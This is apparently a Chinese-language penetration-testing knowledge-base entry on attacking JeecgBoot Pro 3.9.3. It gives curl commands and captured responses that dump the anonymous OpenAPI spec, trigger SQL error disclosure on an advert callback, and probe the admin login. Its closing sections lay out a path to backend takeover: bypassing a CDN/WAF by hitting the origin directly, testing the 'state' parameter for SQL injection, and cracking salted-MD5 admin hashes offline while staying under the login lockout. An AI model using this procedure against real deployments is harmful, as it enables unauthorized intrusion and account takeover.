# JeecgBoot Pro 3.9.3 非预期 OpenAPI + advert 回调 SQL 异常回显

## 前置条件
- JeecgBoot Pro（3.9.x，Spring Boot + springdoc-openapi）后台对外可达；本例为裸 nginx 1.28.3 直出、无 CDN/WAF。
- 零凭据：不需要 Cookie / Authorization / token / 自定义头。
- 本机若配系统代理，curl 必须 `--noproxy '*'`，否则代理页会造出假 200。

## 步骤 1：匿名读取全量 OpenAPI
```bash
curl -sS -k --noproxy '*' -D docs.hdr -o api-docs.json \
  "https://<HOST>/jeecgboot/v3/api-docs"
```
实测响应头/体：
```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 506946
{"openapi":"3.0.1","info":{"title":"OpenAPI definition"}, ... }
```
统计（本地复算）：
- paths = **757**
- tags（controller）= **64**
- servers = `[{"url":"http://<HOST>/jeecg-boot/","description":"Generated server url"}]`
- 一级前缀分布：`sys` 586 / `advert` 138 / `openapi` 25 / `system` 7
- Top controller：system-api(116)、sys-user(79)、sys-tenant(54)、sys-dict(32)、sys-depart(29)、sys-permission(24)、用户登录(24)、third-app(21)、角色首页配置(20)、sys-announcement(20)

swagger-ui（同站）亦可匿名打开，便于人工翻接口。

### 步骤 1b：文档里还泄露了口令存储模型（SysUser）
`components.schemas.SysUser.properties` 直接给出后台账号模型的字段口径：
- `password`（对象引用）
- `salt`：`{"type":"string","description":"md5密码盐"}`

含义：JeecgBoot 后台口令为「加盐 MD5」形态。一旦从别的面（SQL 异常/备份/导出/接口越权）拿到 `sys_user` 行的 password 与 salt，
即可离线做字典/彩虹表比对，无需在线撞库、不触发登录锁定。这是本条从「接口地图」升级为「后台接管前置情报」的关键点。
（本条只确认字段存在与语义，未验证任何口令。）

## 步骤 2：advert 回调的 SQL 异常回显
```bash
curl -sS -k --noproxy '*' "https://<HOST>/jeecgboot/advert/index/apiCallBack?state=test"
```
实测（200，635B）：
```json
{"code":500,"message":"操作失败，\n### Error querying database.  Cause: java.sql.SQLSyntaxErrorException: Table 'advert.ad_log_' doesn't exist\n### The error may exist in URL [jar:nested:/usr/local/advert/jeecg-system-start-3.9.3.jar/!BOOT-INF/lib/jeecg-system-biz-3.9.3.jar!/org/jeecg/modules/advert/mapper/xml/LogMapper.xml]\n### The error may involve defaultParameterMap\n### SQL: SELECT * FROM ad_log_ WHERE id = ?\n### Cause: java.sql.SQLSyntaxErrorException: Table 'advert.ad_log_' doesn't exist\n; bad SQL grammar []","result":null,"success":false}
```
泄露面：库名 `advert`、日志表 `advert.ad_log_`、部署绝对路径 `/usr/local/advert/`、jar 版本 `jeecg-system-start-3.9.3.jar`、Mapper `LogMapper.xml`、完整 SQL 语句。
注：`state` 被拼进了表名后缀（`ad_log_` 后为空），该参数正是后续 SQL 注入的观察点——但本条只确认「异常回显」，未验证可注入。

## 步骤 2b：阴性对照（证明是 anon 白名单特例，不是整站放行）
```bash
curl -sS -k --noproxy '*' "https://<HOST>/jeecgboot/sys/dict/loadDict/sex?keyword="
curl -sS -k --noproxy '*' "https://<HOST>/jeecgboot/qa<随机串>"
```
实测：
```json
{"success":false,"message":"token为空!","code":401,"result":null,"timestamp":...}
```
→ 同一上下文下普通业务叶被 Shiro 拦成 401「token为空!」，只有 api-docs 等少数叶被误置为 anon。
缺这条对照时，容易被误判为「整站无鉴权」，结论与定级都会错。

## 步骤 3：登录端点定性（只打 1 次，不凭据强度验证）
```bash
curl -sS -k --noproxy '*' -X POST "https://<HOST>/jeecgboot/sys/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"<REDACTED>"}'
```
实测：
```json
{"code":500,"message":"该用户登录失败次数过多，请于10分钟后再次登录！","result":null,"success":false}
```
→ admin 账号存在，且已处于失败锁定态；JeecgBoot 登录前置图形验证码（/jeecgboot/sys/getCheckCode），本条未取得会话。

## 判据
1. `/jeecgboot/v3/api-docs` 返回 200 + `application/json` + 可解析 JSON 且 paths 达数百条 → 成立。
2. `components.schemas.SysUser` 含 `password` 与 `salt`（description 含「md5密码盐」）→ 口令存储模型一并泄露。
3. 阴性对照叶返回 `401 /「token为空!」` → 证明是 anon 白名单特例，不是整站无鉴权。
4. `advert/index/apiCallBack` 返回体含 `SQLSyntaxErrorException` 与 `jar:nested:` → 成立（异常回显）。
5. 以上同时命中即确认：非预期暴露面 + 内部实现细节双泄露。

## 失败常见原因
- 前缀不对：试 `/v3/api-docs`、`/jeecgboot/v3/api-docs`、`/jeecg-boot/v3/api-docs`；看 404 页字节数区分 nginx 默认页与应用页。
- 有 CDN/WAF：先 `--resolve <HOST>:443:<ORIGIN_IP>` 直连源站。
- 返回 HTML：被反代改写/鉴权跳转，不算成立。
- 只测主域：同一后端常挂第二 vhost 与无关品牌域（见 kb `jeecgboot-apidocs-multivhost-unrelated-brand-exposure`），Host 维度要横向覆盖。

## 后续可利用方向（未在本条验证）
- 757 路由中筛只读接口做匿名探测（用户列表、租户、字典、三方应用 appSecret）；注意每叶都要单发确认，不要因为 api-docs 可读就假设业务叶也放行。
- `apiCallBack` 的 `state` 参与表名拼接，是 SQL 注入候选（需逐字符验证，勿直接下结论）。
- 拿到 `sys_user` 行（任一泄露途径）后，按 SysUser 的 password + salt（md5 盐）离线破解，再走登录叶；注意在线登录有 5 次失败锁定与图形码，别把锁定桶打满。